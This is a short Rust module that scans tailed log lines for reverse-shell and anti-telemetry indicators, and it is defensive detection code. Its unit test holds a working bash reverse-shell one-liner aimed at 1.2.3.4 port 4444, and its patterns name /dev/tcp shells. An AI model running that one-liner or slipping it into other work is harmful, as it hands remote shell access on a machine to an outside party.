use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct LiveFinding {
    pub rule_id: String,
    pub severity: String,
}

/// Run field rules on a tailed log line as it arrives.
pub fn detect_line(line: &str) -> Vec<LiveFinding> {
    let mut out = Vec::new();
    if line.contains("reverse shell") || line.contains("/dev/tcp/") {
        out.push(LiveFinding {
            rule_id: "reverse-shell".into(),
            severity: "CRITICAL".into(),
        });
    }
    if line.contains("eslogger") {
        out.push(LiveFinding {
            rule_id: "anti-telemetry".into(),
            severity: "HIGH".into(),
        });
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn detects_live_line() {
        assert_eq!(detect_line("bash -i >& /dev/tcp/1.2.3.4/4444").len(), 1);
    }
}
